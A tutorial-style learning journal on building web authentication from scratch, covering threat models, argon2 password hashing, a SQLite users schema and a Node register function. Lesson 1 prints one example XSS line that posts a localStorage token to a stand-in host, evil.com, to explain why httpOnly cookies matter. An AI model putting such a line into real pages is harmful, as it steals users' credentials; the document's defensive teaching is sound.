# Building an Authentication System — From Scratch

> A learning journal. Each lesson covers a concept *and* the reasoning behind it.
> The goal isn't a working auth system — it's understanding *why* auth is built the way it is.

---

## The Full Roadmap

1. **What is auth, really?** — Authentication vs Authorization
2. **The threat model** — Who's attacking, and what we're defending against
3. **Password storage** — Hashing, salting, why "just encrypt it" is wrong
4. **The data layer** — What a `users` table actually needs
5. **Sessions vs JWTs** — The two big approaches, and when each fits
6. **Cookies & how the browser carries identity** — `httpOnly`, `Secure`, `SameSite`
7. **Registration flow** — End-to-end
8. **Login flow** — End-to-end
9. **Protected routes & middleware** — How a server knows "this request is you"
10. **Logout** — Harder than it sounds
11. **Hardening** — CSRF, rate limiting, password reset, email verification

---

## Lesson 1 — What Authentication Actually Is

### Core distinction

- **Authentication** = "Who are you?" → proving identity
- **Authorization** = "What are you allowed to do?" → checking permissions

A login form is authentication. Checking "is this user an admin?" is authorization.
They sound similar but are *completely separate concerns* in code. Mixing them is one of
the most common sources of security bugs — e.g., a route that checks "is logged in" but
forgets to check "is allowed to view *this specific* resource".

### The core problem auth solves

HTTP is **stateless**. Every request to the server is anonymous and independent — the
server has no memory that you logged in two seconds ago. So we need a mechanism where:

1. The user proves who they are *once* (login).
2. The server hands them a **credential** (a session ID, or a token).
3. The browser sends that credential with every subsequent request.
4. The server checks that credential and says "ah, this is user #42".

That credential is the heart of authentication. Everything else — cookies, JWTs,
sessions, hashing — is just plumbing around *how to safely create, transport, store,
and invalidate* that credential.

### Why not send username + password every request?

Three real reasons:

1. **Exposure surface (security).** Every transmission is another chance for
   interception. More importantly, to *send* the password every request, the browser
   would have to *store it somewhere accessible*. That storage becomes the prize.
   You'd be making the password the working credential, instead of treating it as a
   one-time secret used only at login.

2. **UX.** If we didn't store it, the user would have to re-type their password for
   every click. Unusable.

3. **Blast radius if leaked.** A password is *long-lived* (users keep it for months/years,
   often reuse it on other sites). A session ID is *short-lived and revocable* — we can
   kill it from the server side instantly. So we want the thing flying around the
   network to be the *disposable* credential, not the *master* credential.

> **Key principle:** Auth design is about minimizing the lifetime and power of any
> credential that travels.

### Why not localStorage for the credential?

The big problem is **XSS — Cross-Site Scripting**. Any JavaScript running on your page
can read `localStorage`. If an attacker injects a single `<script>` (via a vulnerable
npm package, a comment field that renders unescaped HTML, a browser extension, etc.),
they can do:

```js
fetch('https://evil.com/steal', { method: 'POST', body: localStorage.getItem('token') })
```

and the user's credential is gone. There is no defence after the injection happens.

Compare this with a cookie marked `httpOnly` — that cookie is *invisible to JavaScript*.
Even if an attacker injects JS on your page, they cannot read it. The browser will still
attach it to requests, but JS can't see the value. That single flag closes off an entire
category of attack.

> **Rule of thumb:** never put long-lived auth credentials in `localStorage`.
> Use `httpOnly` cookies.

---

## Lesson 2 — The Threat Model

Before you pick *any* security technology, you have to know **what you're defending
against**. Otherwise you'll either over-engineer (paranoid + slow + complex) or
under-engineer (one bug = total compromise).

### The realistic threats for a typical web app login

| # | Threat | Plain English |
|---|---|---|
| 1 | **Password database leak** | DB gets stolen (insider, SQL injection, backup leak). Attacker now has every user's password. |
| 2 | **Credential stuffing / brute force** | Attacker tries millions of `email + password` combos against your login endpoint, using passwords leaked from *other* sites. |
| 3 | **Network interception (MITM)** | Attacker on the same Wi-Fi reads traffic, steals passwords or session IDs in flight. |
| 4 | **XSS (Cross-Site Scripting)** | Malicious JS runs on your page and tries to steal the credential. |
| 5 | **CSRF (Cross-Site Request Forgery)** | A different website tricks the user's browser into making a request to *your* site using their existing session. |
| 6 | **Session hijacking** | Attacker gets hold of a valid session ID (via XSS, packet sniff, etc.) and impersonates the user. |
| 7 | **Account enumeration** | "This email is not registered" tells an attacker which emails are valid users. |
| 8 | **Replay attacks** | Attacker captures a legitimate request and replays it later. |

### Defenses → Threats mapping

Every design choice in this project maps to defending one of these threats:

| Defense | Threat |
|---|---|
| HTTPS / TLS | Network interception |
| Password hashing (bcrypt/argon2) | DB leak |
| Rate limiting on login | Brute force / credential stuffing |
| `httpOnly` cookies | XSS |
| `SameSite` cookies / CSRF tokens | CSRF |
| Generic error messages ("invalid credentials") | Account enumeration |
| Short session expiry / rotation | Session hijacking |

> When someone says "hash the password with bcrypt", you should immediately think
> *"that's defending threat #1 — DB leak"*. When you see `SameSite=Lax` cookie,
> think *"#5 — CSRF"*. Every line of auth code has a *reason*.

---

## Lesson 3 — How to Store a Password (and why "just encrypt it" is wrong)

We walk through the bad approaches first so you *feel* why the right approach is
right.

### Attempt 1: Store plaintext

```
users: { email: "ana@x.com", password: "hunter2" }
```

**Why catastrophic:** Threat #1 — DB leak. The moment anyone gets read access to your
database (SQL injection, a leaked backup, a rogue employee, a misconfigured S3 bucket),
every user's password is exposed. Worse, users *reuse* passwords — so your leak now
compromises their Gmail, bank, everything.

> **Rule:** the server should never need to know the user's actual password, not even
> briefly, after registration is complete.

### Attempt 2: Encrypt the password

Common beginner instinct: "I'll AES-encrypt with a secret key. If the DB leaks, the
attacker only has ciphertext."

**Why still wrong:** Encryption is **reversible** — there's a key that decrypts it.
Where do you store that key?

- On the same server? Then if the server is compromised (which is *exactly* how DB
  leaks usually happen), the key leaks too. Same as plaintext.
- On a separate KMS? Better — but your login service still has to *call* that KMS for
  every login. A compromised login service can still decrypt everything.

The deeper principle: **for a password, you don't actually need to recover the
original.** You only need to check "is this the same string the user typed at signup?"
That weaker requirement unlocks a much better tool: **one-way hashing.**

### Attempt 3: Hash with SHA-256 (or MD5)

A hash function is one-way: `hash("hunter2") → 3d35e...` always, but there's no
`unhash()`. To verify a login, hash what the user typed and compare to the stored hash.
The original is never recoverable, even by you.

Sounds perfect. It's not. Two problems:

**Problem A — Rainbow tables.**
Attackers precompute `SHA-256("password")`, `SHA-256("123456")`, `SHA-256("hunter2")`,
… for billions of common passwords. When your DB leaks, they just look up your hashes
in this giant table. Hash matched → password recovered. No "cracking" needed.

**Problem B — Hashes are *fast*.**
SHA-256 is designed to be fast — it can hash *billions* of guesses per second on a
modern GPU. So even if a password isn't in a rainbow table, a brute-force search
through "all 8-character passwords" finishes in hours.

So we need two fixes, one for each problem.

### Fix A — Salting (kills rainbow tables)

A **salt** is a random per-user value mixed into the hash:

```
salt = randomBytes(16)            // unique to this user
stored = hash(salt + password)
```

You store *both* the salt and the resulting hash in the DB. At login, fetch the salt,
recombine, hash, compare.

**Why this kills rainbow tables:** the attacker would have to precompute a *separate*
rainbow table for every single salt. If salts are 16 random bytes, that's 2^128
tables. Infeasible.

Critically, the salt is **not a secret**. It's stored right next to the hash. Its job
isn't secrecy — it's *uniqueness*. Two users with the password "hunter2" will have
completely different stored hashes, so attackers can't even tell which users share a
password.

### Fix B — Slow + memory-hard hash functions (kills brute force)

The fix here is counterintuitive: **make hashing deliberately slow.**

For a legitimate login, hashing taking 200ms is fine — the user notices nothing. For
an attacker trying 10 billion guesses, 200ms × 10 billion = 60+ years. The slowness
*asymmetrically punishes attackers*.

Modern password hash functions:

| Function | Year | Notes |
|---|---|---|
| **bcrypt** | 1999 | Slow, battle-tested, has a "cost factor" you can tune up as hardware improves. Still excellent in 2026. |
| **scrypt** | 2009 | Adds memory cost — makes GPU/ASIC attacks much harder. |
| **argon2** | 2015 | Winner of the Password Hashing Competition. Most modern recommendation. Time cost, memory cost, *and* parallelism cost. |

Two key properties:
1. **Slow** — by design, takes ~100–500ms.
2. **Memory-hard** (argon2, scrypt) — requires lots of RAM per hash, which neutralizes
   GPUs (lots of cores, but each core has little RAM).

These functions handle the salt *for you* — no manual generation. They produce a
single self-contained string like:

```
$argon2id$v=19$m=65536,t=3,p=4$<salt>$<hash>
```

Everything needed to verify (algorithm, parameters, salt, hash) is encoded in that one
string. You store *only* that string in your DB.

### Mental model to remember

When the attacker steals your DB:
- **Plaintext** → instant compromise of every account.
- **SHA-256 + salt** → every password cracked in days with a GPU.
- **bcrypt / argon2 + salt** → years per account, attacker gives up.

You're not making it impossible — you're making it **uneconomical**.

### Open questions (for you to answer before Lesson 4)

1. **Pick an algorithm** — bcrypt or argon2 — and explain (one or two lines) why.
2. **A subtle one:** Suppose two users happen to pick the *exact same* password. With
   proper salting, will their stored hashes look the same or different? Why?

---

## Lesson 3.5 — Confirming the argon2 + salting answers

### Why argon2 specifically

- **Modern recommendation.** Won the Password Hashing Competition (2015) — a
  multi-year academic contest specifically to find the best password hashing
  algorithm. Purpose-engineered against modern attacks.
- **Three independent cost dials:** time cost (iterations), memory cost (RAM per
  hash), and parallelism. You can tune each as hardware improves.
- **Memory-hard.** Attackers use GPUs/ASICs because they have thousands of tiny
  cores — perfect for parallel guessing. But each core has very little RAM.
  Argon2 forces every hash to use, say, 64 MB. A 1000-core GPU can only run ~50
  hashes in parallel instead of 1000. Attack economics collapse.
- **Variants:** `argon2i` (side-channel resistant), `argon2d` (GPU resistant),
  `argon2id` (hybrid — what almost everyone uses).

> **Use `argon2id`.**

### Salting confirmation

Same password produces *different* stored hashes for different users because each
gets a unique random salt mixed in. So even looking at your stolen DB, an
attacker can't tell which users picked the same password — every row looks
unrelated. A beautiful side benefit of salting.

---

## Lesson 4 — Designing the `users` Table

### 4.1 Why we need a data layer

Authentication needs persistent state. Even with stateless tokens (JWT), you
*still* need a `users` table — because the password hash, email, and account
status have to live somewhere durable. **The DB is the source of truth for
identity.**

### 4.2 The minimal schema

```
users
├── id                  → unique stable identifier for this user
├── email               → login identifier, also contact
├── password_hash       → the argon2id string (NEVER the password)
├── email_verified_at   → null until they click the verification email
├── created_at          → auditing, account age, "new user" UX
├── updated_at          → auditing, last profile change
└── last_login_at       → security ("you logged in from a new device")
```

### 4.3 `id` — Auto-increment vs UUID

**Auto-increment integer (`1, 2, 3, …`)**
- ✅ Compact, fast, easy in logs.
- ❌ **Leaks information.** `/users/47` tells the attacker you have ~47 users.
- ❌ Makes IDOR bugs visible — try `/orders/123`, `/orders/124`, iterate.
- ❌ Hard to merge across systems (two DBs both have user `id=1`).

**UUID (`a3f9c1e0-...-7b2d`)**
- ✅ **Unguessable.** Can't enumerate users.
- ✅ Globally unique — safe to generate client-side, safe to merge DBs.
- ❌ Larger (16 bytes vs 4–8), slightly slower indexes — irrelevant at our scale.

> **For auth → use UUIDs.** Specifically `UUID v4` (random) or `UUID v7`
> (random + time-sortable).
>
> **Principle:** Any identifier that appears in a URL or API response should be
> unguessable. IDs *will* leak — design assuming they will.

### 4.4 `email` — More subtle than it looks

**(a) Case insensitivity.** `Ana@X.com` and `ana@x.com` are the same address. No
major mail provider treats local-part as case-sensitive. If you don't normalize,
a user can register "twice".

→ **Always store emails lowercased** (and trimmed). Normalize *before* the
uniqueness check.

**(b) Uniqueness constraint at the DB level.** Not just application code — *the
DB*. Two registration requests can arrive in the same millisecond. Application
"check then insert" has a race condition. Only a DB-level `UNIQUE` constraint is
bulletproof.

**(c) Email is identity AND contact.** If an attacker takes over the email
account, they can usually reset the password. Why "change email" should require
re-authentication, and why critical actions email-confirm.

### 4.5 `password_hash` — What you store

You store the *entire argon2id output string*:

```
$argon2id$v=19$m=65536,t=3,p=4$<base64-salt>$<base64-hash>
```

Why store it all together?
- Algorithm name, parameters (`m`, `t`, `p`), and salt are all embedded.
- When you upgrade parameters later (say, bump memory from 64 MB to 128 MB), old
  hashes still verify — they carry their *original* parameters. New hashes use
  new parameters. Lets you *gradually re-hash users on next login*.

Column type: `TEXT` (or `VARCHAR(255)`). Don't split it into separate columns.

### 4.6 `email_verified_at` — Why a timestamp, not a boolean

Beginners use `email_verified: boolean`. A timestamp is strictly better:

- Still functions as a boolean (`null` = not verified, any value = verified).
- Tells you *when* — useful for support.
- Distinguishes "never verified" from "was verified, then revoked".

> **Pattern:** prefer nullable timestamps over booleans for state changes.
> `deleted_at`, `archived_at`, `confirmed_at`. You get the boolean *and* the
> audit trail for free.

### 4.7 `created_at`, `updated_at`, `last_login_at`

- **`created_at`** — audit & support. Never changes after insert.
- **`updated_at`** — auto-bumped on any update. Debug "when did this row last
  change?"
- **`last_login_at`** — drives "login from new device" emails, dormant-account
  detection.

### 4.8 What you do NOT store

- **The plaintext password.** Ever. Hash on receipt, drop the original before
  the DB transaction completes.
- **Security-question answers in plaintext.** Hash them like passwords.
- **Password history in plaintext** — store hashes of old passwords if you
  enforce "no reuse".
- **Tokens, session IDs, etc.** Belong in *separate tables*. One table = one
  concept.

### 4.9 Indexes

You'll be looking up users by `email` on every login: `SELECT * FROM users WHERE
email = ?`. Without an index, the DB scans every row — fine for 10 users,
painful at 10 million. Add an index on `email`. The `UNIQUE` constraint usually
creates one automatically.

### 4.10 Picking a database for this project

- **SQLite** via `better-sqlite3` — single file, no server, version-controllable
  schema. Plenty for production at small scale.
- (Postgres / MongoDB also fine — concepts transfer 1:1.)

### 4.11 Open task

On paper or in a scratch note, write the `CREATE TABLE users` statement you'd
run in SQLite. Include:

- All 7 columns above
- Types (`TEXT`, `INTEGER`, `DATETIME`, etc.)
- `UNIQUE` and `NOT NULL` constraints where they belong
- Default values where sensible

Don't aim for perfection — share your draft, and I'll mark it up. Then in
Lesson 5 you'll install the libraries and actually create the table.

---

## Lesson 4.5 — Just Enough SQL to Create a Table

### What SQL is

**SQL** = **S**tructured **Q**uery **L**anguage. How you talk to a relational
database. Four core verbs cover 90% of what you'll ever do:

| Verb | Means | When in auth |
|---|---|---|
| `CREATE` | Make a new table | At project start |
| `INSERT` | Add a row | Registration |
| `SELECT` | Read rows | Login (find by email) |
| `UPDATE` | Change a row | Updating `last_login_at` |

### The shape of `CREATE TABLE`

```sql
CREATE TABLE table_name (
  column_name   TYPE   constraint constraint ...,
  column_name   TYPE   constraint constraint ...,
  ...
);
```

A name, a list of columns, each column has a *type* and zero or more
*constraints*. Whole thing ends with a semicolon.

### SQLite data types

| Type | Stores | When to use |
|---|---|---|
| `TEXT` | Strings | UUIDs, emails, password hashes |
| `INTEGER` | Whole numbers | Counts, flags |
| `REAL` | Decimals | Money, measurements (rarely in auth) |
| `BLOB` | Raw bytes | Binary (we won't use) |
| `DATETIME` | Timestamps (stored as TEXT) | `created_at`, etc. |

For our `users` table → everything is `TEXT` or `DATETIME`.

### Constraints

| Constraint | Meaning |
|---|---|
| `PRIMARY KEY` | Unique row identifier. Implies `NOT NULL` and `UNIQUE`. Exactly one per table. |
| `NOT NULL` | Must always have a value. Insert fails otherwise. |
| `UNIQUE` | No two rows can share this value. |
| `DEFAULT <value>` | Used if none provided on insert. Common: `DEFAULT CURRENT_TIMESTAMP`. |

Stack constraints separated by spaces:

```sql
email   TEXT   NOT NULL   UNIQUE
```

→ "an `email` column, text, must have a value, must be unique."

### Worked example (a `books` table — not part of auth)

```sql
CREATE TABLE books (
  id           TEXT      PRIMARY KEY,
  title        TEXT      NOT NULL,
  isbn         TEXT      NOT NULL  UNIQUE,
  page_count   INTEGER,
  created_at   DATETIME  NOT NULL  DEFAULT CURRENT_TIMESTAMP
);
```

Read line by line:
- `id` — unique row identifier, will hold a UUID string.
- `title` — text, required.
- `isbn` — text, required, must be unique.
- `page_count` — number, optional.
- `created_at` — timestamp, required, auto-fills with current time.

### Open task — fill in the blanks for `users`

```sql
CREATE TABLE users (
  id                 ____    ____ ,
  email              ____    ____ ____ ,
  password_hash      ____    ____ ,
  email_verified_at  ____   ,
  created_at         ____    ____   DEFAULT ____ ,
  updated_at         ____    ____   DEFAULT ____ ,
  last_login_at      ____
);
```

Hints:
- `id` → row identifier → which constraint?
- `email` → required, must be unique
- `password_hash` → required
- `email_verified_at` → nullable (null = not verified)
- `created_at` / `updated_at` → required, default to current timestamp
- `last_login_at` → nullable (no value until first login)

---

## Lesson 5 — Installing SQLite and Creating the Table for Real

### 5.1 What this lesson does

By the end, you have:
- A SQLite library installed
- A real `auth.db` file on disk
- The `users` table inside it
- A way to verify the table exists

### 5.2 Picking a SQLite library

| Library | Style | Verdict |
|---|---|---|
| `sqlite3` (mapbox) | Async, callback-based, slower | Older, awkward API |
| **`better-sqlite3`** | **Synchronous**, fastest | What we use |

"Sync in Node?" For *network calls*, sync is bad — 50–500ms blocks the event
loop. But SQLite is a **local file**; reads/writes take microseconds. The cost
of pretending it's async outweighs the savings. `better-sqlite3` is sync, and
*faster than any async SQLite library*.

> **Principle:** sync is fine when the operation is genuinely fast. Async only
> pays off when the operation is genuinely slow.

### 5.3 File structure

```
auth-sys/
├── app/                  (already exists)
├── db/                   ← NEW
│   ├── schema.sql        ← the CREATE TABLE statement
│   └── init.mjs          ← runs schema.sql against auth.db
├── auth.db               ← created on first run; gitignored
└── package.json
```

**Why split schema and code?**
- `schema.sql` is human-readable, version-controlled, language-agnostic.
- `init.mjs` is just the *runner*. Trivial logic.

The seed of a **migrations system**. For now, one file = one truth about schema.

### 5.4 Step 1 — Install the library

```
npm install better-sqlite3
npm install --save-dev @types/better-sqlite3
```

First install may take 30 seconds because the native C++ binding compiles.

### 5.5 Step 2 — Create `db/schema.sql`

Create a `db/` folder and a `schema.sql` file containing only the corrected
`CREATE TABLE users` statement from Lesson 4.5.

### 5.6 Step 3 — Create `db/init.mjs`

Building blocks:

| Block | Purpose |
|---|---|
| `import Database from 'better-sqlite3'` | The DB library |
| `import { readFileSync } from 'node:fs'` | Read `schema.sql` |
| `new Database('auth.db')` | Open/create DB file, returns a `db` object |
| `db.exec(sqlString)` | Run one or more SQL statements |

Skeleton:

```js
import Database from 'better-sqlite3';
import { readFileSync } from 'node:fs';

const db = new Database('auth.db');
const schema = readFileSync('./db/schema.sql', 'utf-8');
db.exec(schema);
console.log('✅ Database initialized: users table created.');
```

### 5.7 Step 4 — Add an npm script

In `package.json`:

```json
"scripts": {
  "dev": "next dev",
  "build": "next build",
  "start": "next start",
  "lint": "eslint",
  "db:init": "node db/init.mjs"
}
```

Documented commands beat remembered ones.

### 5.8 Step 5 — Gitignore the DB file

Add to `.gitignore`:
```
auth.db
```

> **Principle:** version-control *the schema*, not *the data*. Schema is code;
> data is state.

### 5.9 Step 6 — Run it

```
npm run db:init
```

Expect:
```
✅ Database initialized: users table created.
```

### 5.10 Step 7 — Verify

**Option A — `sqlite3` CLI:**
```
sqlite3 auth.db
sqlite> .schema users
sqlite> .exit
```

**Option B — Node check script (`db/check.mjs`):**
```js
import Database from 'better-sqlite3';
const db = new Database('auth.db');
const info = db.prepare("SELECT sql FROM sqlite_master WHERE name = 'users'").get();
console.log(info);
```

### 5.11 Heads-up about re-running

Running `npm run db:init` twice will fail — `CREATE TABLE` errors if the table
already exists. That's intentional; silent re-creation would be dangerous.
Later we'll learn `CREATE TABLE IF NOT EXISTS` and proper migrations.

---

## Lesson 6 — The Registration Flow (Logic Layer)

We build the `register()` function — pure logic, no HTTP yet. Separating
business logic from framework code is a real engineering principle.

### 6.1 What registration mechanically is

Given `{ email, password }`, the server must:

1. **Validate** inputs
2. **Normalize** the email (lowercase, trim)
3. **Generate** a unique user ID (UUID)
4. **Hash** the password with argon2id
5. **Insert** into `users`
6. **Handle** duplicate email
7. **Return** success/error

### 6.2 Input validation — what & why

- **Data integrity.** Garbage in DB is hard to clean up later.
- **Security.** Untrusted input is the source of *most* web vulns. Validate at
  the boundary.

> Validate **at the server, always**. Client-side validation is for UX. An
> attacker bypasses your form and hits your endpoint with `curl`.

Checks for us:

| Field | Check | Why |
|---|---|---|
| `email` | non-empty string containing `@` and a `.` | No perfect regex exists — the real test is email verification (Lesson 11) |
| `password` | length ≥ 8 | See below |

**Why not enforce uppercase + special chars?** NIST 800-63B advises *against* it:
- Users respond by picking predictable patterns (`Password1!`, `Welcome2024!`).
  False sense of safety, reduced entropy.
- *Length* matters far more than complexity.

Modern best practice:
1. Enforce a **minimum length** (8–12).
2. Optionally, check against a **breached-password list** (Have I Been Pwned).

### 6.3 Email normalization

```js
const normalizedEmail = email.trim().toLowerCase();
```

Must happen *before* the uniqueness check, or `Ana@x.com` and `ana@x.com` slip
through as two users.

### 6.4 Generating user IDs

Node built-in — no library:

```js
import { randomUUID } from 'node:crypto';
const id = randomUUID();
```

UUID v4: 122 random bits, cryptographically secure. Unguessable.

### 6.5 The argon2 library

```
npm install argon2
```

The two functions you'll ever use:

```js
import argon2 from 'argon2';

const hash = await argon2.hash(plainPassword, { type: argon2.argon2id });
const ok   = await argon2.verify(storedHash, plainPassword);
```

- Both **async** — argon2 is intentionally slow; sync would block.
- Salt + parameters live *inside* the stored hash string. You don't manage them.

### 6.6 The reusable DB connection — `lib/db.mjs`

`db/` is for schema/init scripts. `lib/` is for reusable internal modules.

```js
import Database from 'better-sqlite3';

const db = new Database('auth.db');
db.pragma('journal_mode = WAL');

export default db;
```

**WAL (Write-Ahead Logging):** SQLite's default journal mode locks the whole DB
for writes. WAL lets reads and writes happen concurrently. Recommended for any
multi-user app. Set once on startup.

### 6.7 The `register` function — block by block

Create `lib/register.mjs`:

```js
import argon2 from 'argon2';
import { randomUUID } from 'node:crypto';
import db from './db.mjs';

export async function register({ email, password }) {
  // Step 1 — validate
  if (typeof email !== 'string' || !email.includes('@')) {
    throw new Error('Invalid email');
  }
  if (typeof password !== 'string' || password.length < 8) {
    throw new Error('Password must be at least 8 characters');
  }

  // Step 2 — normalize
  const normalizedEmail = email.trim().toLowerCase();

  // Step 3 — hash
  const passwordHash = await argon2.hash(password, { type: argon2.argon2id });

  // Step 4 — id
  const id = randomUUID();

  // Step 5 — insert (with duplicate-email handling, see 6.8)
  const stmt = db.prepare(`
    INSERT INTO users (id, email, password_hash)
    VALUES (?, ?, ?)
  `);
  try {
    stmt.run(id, normalizedEmail, passwordHash);
  } catch (err) {
    if (err.code === 'SQLITE_CONSTRAINT_UNIQUE') {
      throw new Error('Email already registered');
    }
    throw err;
  }

  return id;
}
```

**Notes on the insert:**
- `db.prepare(...)` compiles SQL once into a fast reusable statement.
- `?` are **parameter placeholders** — the library substitutes values safely.
  This is how you prevent **SQL injection**. Never build SQL by string
  concatenation of user input.
- `.run(...)` is for inserts/updates. `.get()`/`.all()` for selects.
- We don't insert `created_at`/`updated_at` — defaults handle them.
- We don't insert `email_verified_at`/`last_login_at` — they stay null.

### 6.8 Duplicate-email error handling

The `UNIQUE` constraint on `email` makes SQLite throw with
`code === 'SQLITE_CONSTRAINT_UNIQUE'`. We catch *that specific code* and
translate; re-throw anything else.

> **Why re-throw unknown errors?** Don't swallow what you didn't anticipate —
> that's how bugs hide.

> **Security note:** returning "email already registered" enables **account
> enumeration** (threat #7). Fully paranoid approach: always return success,
> send an email to the existing address. We'll revisit in Lesson 11.

### 6.9 Manual test — `lib/register.test.mjs`

```js
import { register } from './register.mjs';

const id = await register({ email: 'TEST@Example.com  ', password: 'hunter2hunter2' });
console.log('Registered:', id);

try {
  await register({ email: 'test@example.com', password: 'differentpass99' });
} catch (e) {
  console.log('Expected error:', e.message);
}
```

Run:
```
node lib/register.test.mjs
```

Expected:
- First call: `Registered: <uuid>` (notice email lowercased + trimmed → collision)
- Second call: `Expected error: Email already registered`

### 6.10 What we're deliberately NOT doing yet

| What | When | Why |
|---|---|---|
| HTTP endpoint (`POST /api/register`) | Lesson 7 | Keep logic/framework separate |
| Rate limiting | Lesson 11 | Hardening pass |
| Email verification | Lesson 11 | Needs email infra |
| Account-enumeration defenses | Lesson 11 | Hardening pass |
| Logging in (sessions) | Lesson 8 | Own concept |

> **Principle:** build the simplest correct version first, then layer
> protections on. Doing everything at once = incomprehensible auth code.

---

## Lesson 7 — *(coming next — Next.js API route for registration)*
